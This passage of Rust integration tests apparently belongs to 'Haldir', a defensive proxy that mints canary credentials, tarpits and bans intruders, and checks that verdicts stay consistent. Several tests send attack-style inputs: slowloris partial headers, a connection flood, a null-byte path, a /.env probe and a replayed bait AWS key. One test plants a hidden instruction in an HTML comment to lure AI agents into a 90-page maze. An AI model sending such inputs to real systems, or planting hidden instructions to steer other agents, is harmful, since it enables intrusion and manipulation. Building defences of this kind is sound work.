        let ip = Ipv4Addr::new(198, 51, 100, 100 + n as u8);
        let mut wrong = client.post(format!("http://{addr}{}", check_page().0)).header("X-Forwarded-For", ip.to_string())
            .body(format!("{token}={challenge_id}&{choice}=equal"));
        for (name, value) in headers { wrong = wrong.header(*name, *value); }
        let answer = wrong.send().await.unwrap();
        answers.push((answer.status(), answer.headers()["content-type"].clone()));
        let verdict = ban_table.check(&ActorKey::Ip(ip.into()), None, now_ms());
        assert_eq!(verdict, if banned { BanVerdict::Tarpit } else { BanVerdict::Allow }, "{headers:?}");
    }
    assert!(answers.iter().all(|answer| *answer == answers[7]), "whoever asks cannot tell: {answers:?}");
    let mut recorded = 0;
    for _ in 0..100 {
        recorded = store.count_rows_async().await.unwrap().canary_trips;
        if recorded == 12 { break; }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    assert_eq!(recorded, 12, "each is recorded");
    let _ = shutdown.send(true);
    store.close_async().await.unwrap();
}

#[tokio::test]
async fn test_external_canary_ingest_endpoint() {
    let dir = TempDir::new().unwrap();
    let store = SqliteStore::open(&dir.path().join("haldir.db")).unwrap();

    let engine = CanaryEngine::new(test_keyring(), Vec::new());
    let aws_canary = engine.mint_aws_keypair(CanaryId([0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88]));
    let akia = aws_canary.token.clone();
    let token_hash: [u8; 32] = Sha256::digest(akia.as_bytes()).into();

    let policy = base_policy(DeploymentMode::ForwardAuth);
    let (deps, ban_table) = test_deps(
        Vec::new(),
        engine,
        Some(store.clone()),
        Some(INGEST_SECRET.to_vec()),
    );
    let (_main_addr, admin_addr, shutdown) =
        spawn_haldir(HttpServerConfig::new(policy), deps).await;

    let body = serde_json::to_vec(&json!({
        "kind": "aws_access_key",
        "token": akia,
        "source": "aws_cloudtrail",
        "actor_ip": "198.51.100.99",
        "ttl_secs": 3600
    }))
    .unwrap();

    let client = reqwest::Client::new();

    // 1. Invalid signature is rejected with 401 and does NOT ban.
    let bad = client
        .post(format!("http://{admin_addr}/_haldir/ingest/canary-trip"))
        .header("Content-Type", "application/json")
        .header("X-Haldir-Signature-256", "sha256=deadbeef")
        .body(body.clone())
        .send()
        .await
        .unwrap();
    assert_eq!(bad.status(), StatusCode::UNAUTHORIZED);
    assert_eq!(
        ban_table.check(
            &ActorKey::Ip(IpAddr::V4(Ipv4Addr::new(198, 51, 100, 99))),
            Some(token_hash),
            now_ms()
        ),
        BanVerdict::Allow
    );

    // 2. Valid HMAC-SHA256 signature revokes credential in BanTable + enqueues outbox.
    let sig = compute_hmac_sha256_header(INGEST_SECRET, &body).unwrap();
    let ok = client
        .post(format!("http://{admin_addr}/_haldir/ingest/canary-trip"))
        .header("Content-Type", "application/json")
        .header("X-Haldir-Signature-256", sig)
        .body(body)
        .send()
        .await
        .unwrap();
    assert_eq!(ok.status(), StatusCode::ACCEPTED);

    assert_eq!(
        ban_table.check(
            &ActorKey::Ip(IpAddr::V4(Ipv4Addr::new(203, 0, 113, 250))),
            Some(token_hash),
            now_ms()
        ),
        BanVerdict::Drop
    );
    assert_eq!(
        ban_table.check(
            &ActorKey::Ip(IpAddr::V4(Ipv4Addr::new(198, 51, 100, 99))),
            None,
            now_ms()
        ),
        BanVerdict::Drop
    );

    let pending = store.claim_pending_outbox_async(now_ms() + 1000, 10).await.unwrap();
    assert!(
        pending
            .iter()
            .any(|row| matches!(row.action, EnforcementAction::RevokeCredential { .. })),
        "expected RevokeCredential outbox command, got: {pending:?}"
    );

    let _ = shutdown.send(true);
    store.close_async().await.unwrap();
}

/// Shadow mode observes. The other detectors record an audit-only command there; this endpoint
/// banned the address and revoked the credential, in memory and through every outbound driver.
#[tokio::test]
async fn test_external_canary_ingest_in_shadow_mode_only_records() {
    let dir = TempDir::new().unwrap();
    let store = SqliteStore::open(&dir.path().join("haldir.db")).unwrap();
    let mut policy = base_policy(DeploymentMode::ForwardAuth);
    policy.shadow_mode = true;
    let (deps, ban_table) = test_deps(
        Vec::new(),
        CanaryEngine::new(test_keyring(), Vec::new()),
        Some(store.clone()),
        Some(INGEST_SECRET.to_vec()),
    );
    let (_main_addr, admin_addr, shutdown) = spawn_haldir(HttpServerConfig::new(policy), deps).await;

    let token = "AKIAEXAMPLESHADOW000";
    let token_hash: [u8; 32] = Sha256::digest(token.as_bytes()).into();
    let body = serde_json::to_vec(&json!({
        "kind": "aws_access_key", "token": token, "source": "aws_cloudtrail", "actor_ip": "198.51.100.99"
    }))
    .unwrap();
    let resp = reqwest::Client::new()
        .post(format!("http://{admin_addr}/_haldir/ingest/canary-trip"))
        .header("Content-Type", "application/json")
        .header("X-Haldir-Signature-256", compute_hmac_sha256_header(INGEST_SECRET, &body).unwrap())
        .body(body)
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::ACCEPTED);
    let answer: Value = resp.json().await.unwrap();

    for (ip, credential) in [([198, 51, 100, 99], None), ([203, 0, 113, 250], Some(token_hash))] {
        let actor = ActorKey::Ip(IpAddr::V4(Ipv4Addr::from(ip)));
        assert_eq!(ban_table.check(&actor, credential, now_ms()), BanVerdict::Allow, "{ip:?}");
    }
    let pending = store.claim_pending_outbox_async(now_ms() + 1000, 10).await.unwrap();
    assert!(
        matches!(pending.as_slice(), [row] if matches!(row.action, EnforcementAction::AuditOnly { .. })),
        "nothing to enforce may be queued: {pending:?}"
    );
    // The trip itself is still recorded, with its true decision.
    let events = store.list_audit_events_async(10).await.unwrap();
    assert_eq!(events.len(), 1);
    assert_eq!((events[0].decision.as_str(), events[0].shadow_mode), ("audit_only", true));
    assert_eq!(events[0].containment, haldir_core::ContainmentState::Monitored);
    assert_eq!(answer["status"], "shadow_audit_only");

    let _ = shutdown.send(true);
    store.close_async().await.unwrap();
}

#[tokio::test]
async fn test_vlm_trap_does_not_downgrade_blocked_actor_to_tarpit() {
    let mut policy = base_policy(DeploymentMode::Standalone);
    policy.blocked_ai_sink = BlockedAiSink::Drop;

    let (deps, ban_table) = test_deps(
        Vec::new(),
        CanaryEngine::new(test_keyring(), Vec::new()),
        None,
        None,
    );
    let (addr, _admin_addr, shutdown) = spawn_haldir(HttpServerConfig::new(policy), deps).await;

    let ip = IpAddr::V4(Ipv4Addr::new(198, 51, 100, 89));
    let client = reqwest::Client::new();
    // Actor obtains a valid token before being dropped.
    let html = client
        .get(format!("http://{addr}{}?kind=muller_lyer", check_page().0))
        .header("X-Forwarded-For", "198.51.100.89")
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    let challenge_id = check_token(&html);

    ban_table.apply(
        &EnforcementCommand::new(
            EnforcementAction::DropIp { ip, ttl_secs: 600 },
            None,
            1,
            now_ms(),
            600,
        ),
        now_ms(),
    );

    // Once dropped, both GET and POST of the page return 403 and never downgrade Drop.
    let get_after_drop = client
        .get(format!("http://{addr}{}?kind=muller_lyer", check_page().0))
        .header("X-Forwarded-For", "198.51.100.89")
        .send()
        .await
        .unwrap();
    assert_eq!(get_after_drop.status(), StatusCode::FORBIDDEN);

    let submit = client
        .post(format!("http://{addr}{}", check_page().0))
        .header("X-Forwarded-For", "198.51.100.89")
        .json(&json!({ check_page().1[0]: challenge_id, check_page().1[1]: "equal" }))
        .send()
        .await
        .unwrap();
    assert_eq!(submit.status(), StatusCode::FORBIDDEN);
    assert_eq!(
        ban_table.check(&ActorKey::Ip(ip), None, now_ms()),
        BanVerdict::Drop
    );

    let _ = shutdown.send(true);
}

#[tokio::test]
async fn test_standalone_env_aws_canary_triggers_sigv4_block() {
    let policy = base_policy(DeploymentMode::Standalone);
    let (deps, ban_table) = test_deps(
        Vec::new(),
        CanaryEngine::new(test_keyring(), Vec::new()),
        None,
        None,
    );
    let (addr, admin_addr, shutdown) = spawn_haldir(HttpServerConfig::new(policy), deps).await;

    let client = reqwest::Client::new();
    let env_body = client
        .get(format!("http://{addr}/.env"))
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap();
    let akia = env_body
        .lines()
        .find_map(|line| line.strip_prefix("AWS_ACCESS_KEY_ID="))
        .map(str::trim)
        .expect("AWS_ACCESS_KEY_ID in /.env");
    assert!(akia.starts_with("AKIA"));
    let token_hash: [u8; 32] = Sha256::digest(akia.as_bytes()).into();

    let sigv4 = format!(
        "AWS4-HMAC-SHA256 Credential={akia}/20261220/us-east-1/s3/aws4_request, SignedHeaders=host, Signature=deadbeef"
    );
    let replay = client
        .get(format!("http://{admin_addr}/_haldir/check"))
        .header("X-Forwarded-For", "198.51.100.66")
        .header("X-Forwarded-Uri", "/api/v2/items")
        .header("Authorization", sigv4)
        .send()
        .await
        .unwrap();
    assert_eq!(replay.status(), StatusCode::FORBIDDEN);
    assert_eq!(replay.headers().get("x-haldir-decision").unwrap(), "block");
    assert_eq!(
        ban_table.check(
            &ActorKey::Ip(IpAddr::V4(Ipv4Addr::new(203, 0, 113, 251))),
            Some(token_hash),
            now_ms()
        ),
        BanVerdict::Drop
    );
    assert_eq!(
        ban_table.check(
            &ActorKey::Ip(IpAddr::V4(Ipv4Addr::new(198, 51, 100, 66))),
            None,
            now_ms()
        ),
        BanVerdict::Drop
    );

    let _ = shutdown.send(true);
}

#[tokio::test]
async fn test_http_header_read_timeout_and_pre_http_connection_cap() {
    // Part A: slowloris incomplete HTTP/1 headers are closed by header_read_timeout.
    let policy_a = base_policy(DeploymentMode::Standalone);
    let mut cfg_a = HttpServerConfig::new(policy_a);
    cfg_a.header_read_timeout = Duration::from_millis(150);
    let (deps_a, _) = test_deps(
        Vec::new(),
        CanaryEngine::new(test_keyring(), Vec::new()),
        None,
        None,
    );
    let (addr_a, _admin_a, shutdown_a) = spawn_haldir(cfg_a, deps_a).await;

    let mut slow = TcpStream::connect(addr_a).await.unwrap();
    slow.write_all(b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\n")
        .await
        .unwrap();
    let mut buf = [0u8; 64];
    let read_res = tokio::time::timeout(Duration::from_secs(2), slow.read(&mut buf))
        .await
        .expect("header_read_timeout should close slowloris peer promptly");
    assert!(
        matches!(read_res, Ok(0) | Err(_)),
        "expected EOF/reset on slow headers, got {read_res:?}"
    );
    let _ = shutdown_a.send(true);

    // Part B: pre-HTTP connection cap sheds excess TCP sockets before spawning tasks.
    let policy_b = base_policy(DeploymentMode::Standalone);
    let mut cfg_b = HttpServerConfig::new(policy_b);
    cfg_b.max_connections = Some(2);
    cfg_b.header_read_timeout = Duration::from_secs(10);
    let (deps_b, _) = test_deps(
        Vec::new(),
        CanaryEngine::new(test_keyring(), Vec::new()),
        None,
        None,
    );
    let (addr_b, _admin_b, shutdown_b) = spawn_haldir(cfg_b, deps_b).await;

    // Hold 2 connections open by sending partial request lines (still inside 10s header timeout).
    let mut hold1 = TcpStream::connect(addr_b).await.unwrap();
    hold1.write_all(b"GET / HTTP/1.1\r\n").await.unwrap();
    let mut hold2 = TcpStream::connect(addr_b).await.unwrap();
    hold2.write_all(b"GET / HTTP/1.1\r\n").await.unwrap();
    tokio::time::sleep(Duration::from_millis(50)).await;

    // 3rd connection exceeds max_connections=2 and must be shed immediately without HTTP response.
    let mut shed = TcpStream::connect(addr_b).await.unwrap();
    let _ = shed
        .write_all(b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
        .await;
    let mut shed_buf = [0u8; 64];
    let shed_res = tokio::time::timeout(Duration::from_secs(2), shed.read(&mut shed_buf))
        .await
        .expect("shed connection should close immediately");
    assert!(
        matches!(shed_res, Ok(0) | Err(_)),
        "3rd connection above cap must be shed without HTTP reply, got {shed_res:?}"
    );

    // Dropping one held connection frees a slot for a normal HTTP request.
    drop(hold1);
    tokio::time::sleep(Duration::from_millis(50)).await;
    let resp = reqwest::Client::new()
        .get(format!("http://{addr_b}/"))
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::OK);

    drop(hold2);
    let _ = shutdown_b.send(true);
}

#[tokio::test]
async fn test_nat_safe_inline_and_forward_auth_isolate_sessions_on_shared_ip() {
    // Part A: Inline mode with nat_safe_inline_blocking = true isolates sessions from 127.0.0.1.
    let upstream_app = Router::new().route(
        "/api/data",
        get(|| async { (StatusCode::OK, "real-upstream-ok") }),
    );
    let (upstream_addr, upstream_shutdown) = spawn_upstream(upstream_app).await;

    let engine_a = CanaryEngine::new(test_keyring(), Vec::new());
    let route_tok = engine_a.mint_stateless(
        CanaryKind::Route,
        CanaryId([0xA1; 8]),
        DEFAULT_HTTP_ROUTE_SCOPE,
    );

    let mut inline_policy = base_policy(DeploymentMode::Inline);
    inline_policy.nat_safe_inline_blocking = true;
    inline_policy.trusted_proxies = Vec::new();
    inline_policy.http.upstream_url = Some(format!("http://{upstream_addr}"));
    inline_policy.http.allowed_origin = "http://127.0.0.1".to_owned();

    let mut cfg_a = HttpServerConfig::new(inline_policy);
    cfg_a.tarpit_chunk_delay = Duration::from_millis(1);
    cfg_a.tarpit_max_chunks = 2;
    let (deps_a, _) = test_deps(Vec::new(), engine_a, None, None);
    let (proxy_addr, _admin_a, shutdown_a) = spawn_haldir(cfg_a, deps_a).await;

    let client = reqwest::Client::new();
    // Client A (BadAgent/1.0) from 127.0.0.1 trips the route canary.
    let trip_a = client
        .get(format!("http://{proxy_addr}/_internal/canary/{route_tok}"))
        .header("user-agent", "BadAgent/1.0")
        .send()
        .await
        .unwrap();
    assert_eq!(trip_a.status(), StatusCode::FORBIDDEN);

    // Client A follow-up on /api/data is diverted to tarpit (never reaches upstream).
    let followup_a = client
        .get(format!("http://{proxy_addr}/api/data"))
        .header("user-agent", "BadAgent/1.0")
        .send()
        .await
        .unwrap();
    let body_a = followup_a.text().await.unwrap();
    assert_ne!(body_a, "real-upstream-ok");

    // Client B (GoodBrowser/2.0) from the SAME IP 127.0.0.1 passes cleanly to upstream.
    let benign_b = client
        .get(format!("http://{proxy_addr}/api/data"))
        .header("user-agent", "GoodBrowser/2.0")
        .send()
        .await
        .unwrap();
    assert_eq!(benign_b.status(), StatusCode::OK);
    assert_eq!(benign_b.text().await.unwrap(), "real-upstream-ok");

    let _ = shutdown_a.send(true);
    let _ = upstream_shutdown.send(true);

    // Part B: ForwardAuth mode with nat_safe_inline_blocking = true isolates shared NAT IP.
    let engine_b = CanaryEngine::new(test_keyring(), Vec::new());
    let route_tok_b = engine_b.mint_stateless(
        CanaryKind::Route,
        CanaryId([0xB2; 8]),
        DEFAULT_HTTP_ROUTE_SCOPE,
    );
    let mut fa_policy = base_policy(DeploymentMode::ForwardAuth);
    fa_policy.nat_safe_inline_blocking = true;
    let (deps_b, _) = test_deps(Vec::new(), engine_b, None, None);
    let (_fa_addr, fa_admin_addr, shutdown_b) =
        spawn_haldir(HttpServerConfig::new(fa_policy), deps_b).await;

    let fa_trip = client
        .get(format!("http://{fa_admin_addr}/_haldir/check"))
        .header("x-forwarded-for", "198.51.100.77")
        .header("x-forwarded-uri", format!("/_internal/canary/{route_tok_b}"))
        .header("user-agent", "BadAgent/1.0")
        .send()
        .await
        .unwrap();
    assert_eq!(fa_trip.status(), StatusCode::FORBIDDEN);

    let fa_a_next = client
        .get(format!("http://{fa_admin_addr}/_haldir/check"))
        .header("x-forwarded-for", "198.51.100.77")
        .header("x-forwarded-uri", "/api/data")
        .header("user-agent", "BadAgent/1.0")
        .send()
        .await
        .unwrap();
    assert_eq!(fa_a_next.headers().get("x-haldir-decision").unwrap(), "tarpit");
    assert_eq!(fa_a_next.headers().get("x-haldir-action").unwrap(), "tarpit");

    let fa_b_next = client
        .get(format!("http://{fa_admin_addr}/_haldir/check"))
        .header("x-forwarded-for", "198.51.100.77")
        .header("x-forwarded-uri", "/api/data")
        .header("user-agent", "GoodBrowser/2.0")
        .send()
        .await
        .unwrap();
    assert_eq!(fa_b_next.status(), StatusCode::OK);
    assert_eq!(fa_b_next.headers().get("x-haldir-decision").unwrap(), "allow");

    let _ = shutdown_b.send(true);
}

#[tokio::test]
async fn test_inline_proxy_skips_html_canary_injection_on_head_and_204() {
    let upstream_app = Router::new()
        .route(
            "/page",
            get(|| async {
                (
                    StatusCode::OK,
                    [("content-type", "text/html; charset=utf-8")],
                    "<html>hi</html>",
                )
            })
            .head(|| async {
                (
                    StatusCode::OK,
                    [
                        ("content-type", "text/html; charset=utf-8"),
                        ("content-length", "15"),
                    ],
                    "",
                )
            }),
        )
        .route(
            "/empty",
            get(|| async {
                (
                    StatusCode::NO_CONTENT,
                    [("content-type", "text/html; charset=utf-8")],
                    "",
                )
            }),
        );
    let (upstream_addr, upstream_shutdown) = spawn_upstream(upstream_app).await;

    let mut policy = base_policy(DeploymentMode::Inline);
    policy.http.upstream_url = Some(format!("http://{upstream_addr}"));
    policy.http.inject_web_canaries = true;
    let (deps, _) = test_deps(
        Vec::new(),
        CanaryEngine::new(test_keyring(), Vec::new()),
        None,
        None,
    );
    let (proxy_addr, _admin_addr, shutdown) =
        spawn_haldir(HttpServerConfig::new(policy), deps).await;

    let client = reqwest::Client::new();
    let stealth_prefix = format!("{}/", haldir_core::derive_stealth_bait_prefix(&NODE_SECRET, None));
    // Normal GET text/html receives stealth HTML canary comment + Link + X-Request-Id.
    let get_resp = client
        .get(format!("http://{proxy_addr}/page"))
        .send()
        .await
        .unwrap();
    assert_eq!(get_resp.status(), StatusCode::OK);
    assert!(!get_resp.headers().contains_key("x-request-trace"));
    assert!(!get_resp.headers().contains_key("x-api-schema-ref"));
    assert!(get_resp.headers().contains_key("x-request-id"));
    assert!(
        get_resp
            .headers()
            .get("link")
            .and_then(|v| v.to_str().ok())
            .is_some_and(|v| v.ends_with(&format!("rel=\"{}\"", haldir_core::stealth_link_rel(&NODE_SECRET))))
    );
    let get_body = get_resp.text().await.unwrap();
    assert!(get_body.contains("<!-- ") && get_body.contains(&stealth_prefix));

    // HEAD response must NOT be corrupted with canary body or trace/link headers.
    let head_resp = client
        .head(format!("http://{proxy_addr}/page"))
        .send()
        .await
        .unwrap();
    assert_eq!(head_resp.status(), StatusCode::OK);
    assert!(!head_resp.headers().contains_key("x-request-id"));
    assert!(!head_resp.headers().contains_key("link"));
    assert_eq!(
        head_resp
            .headers()
            .get("content-length")
            .and_then(|v| v.to_str().ok()),
        Some("15")
    );
    assert!(head_resp.bytes().await.unwrap().is_empty());

    // 204 No Content must NOT be corrupted even with text/html Content-Type.
    let no_content = client
        .get(format!("http://{proxy_addr}/empty"))
        .send()
        .await
        .unwrap();
    assert_eq!(no_content.status(), StatusCode::NO_CONTENT);
    assert!(!no_content.headers().contains_key("x-request-id"));
    assert!(!no_content.headers().contains_key("link"));
    assert!(no_content.bytes().await.unwrap().is_empty());

    let _ = shutdown.send(true);
    let _ = upstream_shutdown.send(true);
}

#[tokio::test]
async fn test_ingest_canary_trip_does_not_mutate_ban_table_when_store_fails() {
    let dir = TempDir::new().unwrap();
    let store = SqliteStore::open(&dir.path().join("closed.db")).unwrap();
    store.close().unwrap();

    let policy = base_policy(DeploymentMode::Standalone);
    let (deps, ban_table) = test_deps(
        Vec::new(),
        CanaryEngine::new(test_keyring(), Vec::new()),
        Some(store),
        Some(INGEST_SECRET.to_vec()),
    );
    let (_addr, admin_addr, shutdown) = spawn_haldir(HttpServerConfig::new(policy), deps).await;

    let payload = json!({
        "kind": "aws_access_key",
        "token": "AKIATESTCLOSEDSTORE01",
        "actor_ip": "203.0.113.199",
        "ttl_secs": 600
    });
    let body = serde_json::to_vec(&payload).unwrap();
    let sig = compute_hmac_sha256_header(INGEST_SECRET, &body).unwrap();

    let resp = reqwest::Client::new()
        .post(format!("http://{admin_addr}/_haldir/ingest/canary-trip"))
        .header("content-type", "application/json")
        .header("x-haldir-signature-256", sig)
        .body(body)
        .send()
        .await
        .unwrap();
    assert_eq!(resp.status(), StatusCode::INTERNAL_SERVER_ERROR);

    let token_hash: [u8; 32] = Sha256::digest(b"AKIATESTCLOSEDSTORE01").into();
    assert_eq!(
        ban_table.check(
            &ActorKey::Ip(IpAddr::V4(Ipv4Addr::new(203, 0, 113, 199))),
            Some(token_hash),
            now_ms()
        ),
        BanVerdict::Allow,
        "BanTable must not mutate when durable SQLite persistence fails"
    );

    let _ = shutdown.send(true);
}

#[tokio::test]
async fn test_tarpit_stream_releases_permit_immediately_on_client_disconnect() {
    let mut policy = base_policy(DeploymentMode::Standalone);
    policy.http.tarpit_permits = 1;
    policy.http.tarpit_idle_timeout_secs = 30;
    let mut cfg = HttpServerConfig::new(policy);
    cfg.tarpit_chunk_delay = Duration::from_secs(30);
    cfg.tarpit_max_chunks = 10;

    let (deps, _) = test_deps(
        Vec::new(),
        CanaryEngine::new(test_keyring(), Vec::new()),
        None,
        None,
    );
    let (addr, _admin_addr, shutdown) = spawn_haldir(cfg, deps).await;

    // Client 1 opens the single tarpit permit, reads the first chunk, and immediately disconnects.
    let mut raw1 = TcpStream::connect(addr).await.unwrap();
    raw1.write_all(b"GET /tarpit/node-a HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
        .await
        .unwrap();
    let mut head_buf = [0u8; 256];
    let n = tokio::time::timeout(Duration::from_secs(2), raw1.read(&mut head_buf))
        .await
        .expect("first tarpit chunk")
        .unwrap();
    assert!(n > 0);
    drop(raw1);

    // Client 2 must acquire the tarpit permit well before the 30s chunk_delay expires.
    let started = Instant::now();
    let mut succeeded = false;
    while started.elapsed() < Duration::from_secs(3) {
        let mut raw2 = TcpStream::connect(addr).await.unwrap();
        raw2.write_all(b"GET /tarpit/node-b HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
            .await
            .unwrap();
        let mut buf2 = [0u8; 256];
        let n2 = tokio::time::timeout(Duration::from_secs(1), raw2.read(&mut buf2))
            .await
            .expect("second tarpit response")
            .unwrap();
        let text = String::from_utf8_lossy(&buf2[..n2]);
        if text.starts_with("HTTP/1.1 200") {
            succeeded = true;
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    assert!(
        succeeded,
        "tarpit permit should release immediately on client disconnect instead of waiting 30s"
    );

    let _ = shutdown.send(true);
}

/// A client that keeps feeding an SSE session it never reads must lose the tarpit permit like one
/// that stays silent.
#[tokio::test]
async fn test_unread_sse_session_releases_its_permit_even_while_it_is_fed() {
    let mut policy = base_policy(DeploymentMode::Standalone);
    policy.http.tarpit_permits = 1;
    policy.http.tarpit_idle_timeout_secs = 1;
    let (deps, _) = test_deps(Vec::new(), CanaryEngine::new(test_keyring(), Vec::new()), None, None);
    let (addr, _admin, shutdown) = spawn_haldir(HttpServerConfig::new(policy), deps).await;

    let mut unread = TcpStream::connect(addr).await.unwrap();
    unread.write_all(b"GET /sse HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n").await.unwrap();
    let mut head = String::new();
    while !head.contains("sessionId=") || !head.ends_with("\n\n\r\n") {
        let mut buf = [0u8; 1024];
        let n = tokio::time::timeout(Duration::from_secs(2), unread.read(&mut buf))
            .await
            .expect("SSE endpoint event")
            .unwrap();
        assert!(n > 0, "SSE stream ended early: {head}");
        head.push_str(&String::from_utf8_lossy(&buf[..n]));
    }
    let messages = head.lines().find_map(|l| l.strip_prefix("data:")).map(str::trim).unwrap().to_owned();

    let client = reqwest::Client::new();
    let (id, mut fed_bytes) = ("i".repeat(128), 0);
    // More than the socket and the client take without reading.
    while fed_bytes < 12 << 20 {
        let fed = client
            .post(format!("http://{addr}{messages}"))
            .json(&json!({ "jsonrpc": "2.0", "id": id, "method": "tools/list" }))
            .send()
            .await
            .unwrap();
        assert_eq!(fed.status(), StatusCode::OK);
        let answer = fed.bytes().await.unwrap().len();
        assert!(answer > 1000, "{answer} bytes");
        fed_bytes += answer;
    }
    tokio::time::sleep(Duration::from_secs(3)).await;

    let second = client.get(format!("http://{addr}/sse")).send().await.unwrap();
    assert_eq!(second.status(), StatusCode::OK, "the unread session still holds the only tarpit permit");
    drop(unread);
    let _ = shutdown.send(true);
}

#[tokio::test]
async fn test_inline_proxy_rejects_null_byte_path_with_400_without_forwarding() {
    use std::sync::atomic::{AtomicUsize, Ordering};

    let upstream_hits = Arc::new(AtomicUsize::new(0));
    let hits_clone = Arc::clone(&upstream_hits);
    let upstream_app = Router::new().fallback(move || {
        let hits = Arc::clone(&hits_clone);
        async move {
            hits.fetch_add(1, Ordering::SeqCst);
            (StatusCode::OK, "upstream-reached")
        }
    });
    let (upstream_addr, upstream_shutdown) = spawn_upstream(upstream_app).await;

    let engine = CanaryEngine::new(test_keyring(), Vec::new());
    let route_tok = engine.mint_stateless(
        CanaryKind::Route,
        CanaryId([0xD4; 8]),
        DEFAULT_HTTP_ROUTE_SCOPE,
    );

    let mut policy = base_policy(DeploymentMode::Inline);
    policy.http.upstream_url = Some(format!("http://{upstream_addr}"));
    let (deps, _) = test_deps(Vec::new(), engine, None, None);
    let (proxy_addr, _admin_addr, shutdown) =
        spawn_haldir(HttpServerConfig::new(policy), deps).await;

    // Raw TCP avoids client-side URI normalization of %00.
    let mut raw = TcpStream::connect(proxy_addr).await.unwrap();
    let req = format!(
        "GET /%00/_internal/canary/{route_tok} HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n"
    );
    raw.write_all(req.as_bytes()).await.unwrap();
    let mut resp = String::new();
    raw.read_to_string(&mut resp).await.unwrap();
    assert!(
        resp.starts_with("HTTP/1.1 400 Bad Request"),
        "expected 400 Bad Request for null-byte path, got: {resp}"
    );
    assert_eq!(
        upstream_hits.load(Ordering::SeqCst),
        0,
        "null-byte path must never be forwarded to upstream"
    );

    // Benign request still passes through cleanly over inline proxy.
    let mut ok_raw = TcpStream::connect(proxy_addr).await.unwrap();
    ok_raw
        .write_all(b"GET /api/ok HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
        .await
        .unwrap();
    let mut ok_resp = String::new();
    ok_raw.read_to_string(&mut ok_resp).await.unwrap();
    assert!(ok_resp.starts_with("HTTP/1.1 200 OK"), "got: {ok_resp}");
    assert!(ok_resp.ends_with("upstream-reached"), "got: {ok_resp}");
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 1);

    let _ = shutdown.send(true);
    let _ = upstream_shutdown.send(true);
}

#[tokio::test]
async fn test_hidden_comment_instruction_traps_ai_agent_in_90_step_zero_llm_maze() {
    use axum::http::header::CONTENT_TYPE;
    use std::sync::atomic::{AtomicUsize, Ordering};

    let upstream_hits = Arc::new(AtomicUsize::new(0));
    let hits_clone = Arc::clone(&upstream_hits);
    let upstream = Router::new().route(
        "/page",
        get(move || {
            let hits = Arc::clone(&hits_clone);
            async move {
                hits.fetch_add(1, Ordering::SeqCst);
                (
                    [(CONTENT_TYPE, "text/html; charset=utf-8")],
                    "<html><body><h1>Docs</h1></body></html>",
                )
            }
        }),
    );
    let (upstream_addr, upstream_shutdown) = spawn_upstream(upstream).await;

    let mut policy = base_policy(DeploymentMode::Inline);
    policy.http.upstream_url = Some(format!("http://{upstream_addr}"));
    policy.http.inject_web_canaries = true;
    policy.llm.enabled = false;
    let mut srv_cfg = HttpServerConfig::new(policy);
    srv_cfg.tarpit_chunk_delay = Duration::ZERO;
    let (deps, _) = test_deps(
        Vec::new(),
        CanaryEngine::new(test_keyring(), Vec::new()),
        None,
        None,
    );
    let (proxy_addr, _admin_addr, shutdown) = spawn_haldir(srv_cfg, deps).await;

    let client = reqwest::Client::new();
    let stealth_prefix = format!("{}/", haldir_core::derive_stealth_bait_prefix(&NODE_SECRET, None));
    let landing_resp = client
        .get(format!("http://{proxy_addr}/page"))
        .send()
        .await
        .unwrap();
    let link_hdr = landing_resp
        .headers()
        .get("link")
        .and_then(|v| v.to_str().ok())
        .expect("the bait link")
        .to_owned();
    let landing = landing_resp.text().await.unwrap();
    assert_eq!(upstream_hits.load(Ordering::SeqCst), 1);
    assert!(!landing.contains("Automated audit"));
    assert!(!landing.contains("/_internal/audit/"));

    // Extract the stealth bait target from RFC 8288 Link header and verify it appears in the HTML comment.
    let trap_path = link_hdr
        .strip_prefix('<')
        .and_then(|s| s.strip_suffix(&format!(">; rel=\"{}\"", haldir_core::stealth_link_rel(&NODE_SECRET))))
        .expect("parse Link header")
        .to_owned();
    assert!(trap_path.starts_with(&stealth_prefix));
    assert!(landing.contains(&trap_path));

    // Obey the hidden instruction and crawl 90 deterministic zero-LLM maze pages.
    let mut visited = std::collections::HashSet::new();
    let mut frontier = std::collections::VecDeque::new();
    let mut discovered = std::collections::HashSet::new();
    frontier.push_back(trap_path.clone());
    discovered.insert(trap_path);

    for _step in 0..90 {
        let next_path = frontier.pop_front().expect("maze frontier must stay non-empty");
        visited.insert(next_path.clone());
        let resp = client
            .get(format!("http://{proxy_addr}{next_path}"))
            .send()
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::OK);
        let body = resp.text().await.unwrap();
        let mut cursor = body.as_str();
        while let Some(pos) = cursor.find("href=\"") {
            let after = &cursor[pos + 6..];
            if let Some(q) = after.find('"') {
                let link = &after[..q];
                if link.starts_with('/') && discovered.insert(link.to_owned()) {
                    frontier.push_back(link.to_owned());
                }
                cursor = &after[q + 1..];
            } else {
                break;
            }
        }
    }

    let remaining = discovered.len().saturating_sub(visited.len());
    assert_eq!(visited.len(), 90);
    assert!(
        remaining >= 50,
        "whoever reads on finds more than they have read: {remaining} left of {}",
        discovered.len()
    );
    assert_eq!(
        upstream_hits.load(Ordering::SeqCst),
        1,
        "once trapped in maze, zero requests ever reach real upstream"
    );

    let _ = shutdown.send(true);
    let _ = upstream_shutdown.send(true);
}

#[tokio::test]
async fn test_http_reload_handle_swaps_policy_canaries_secrets_and_reports_restart_diff() {
    let upstream = Router::new().route(
        "/probe",
        get(|| async { (StatusCode::OK, "real-upstream-probe") }),
    );
    let (upstream_addr, upstream_shutdown) = spawn_upstream(upstream).await;

    let mut policy = base_policy(DeploymentMode::Inline);
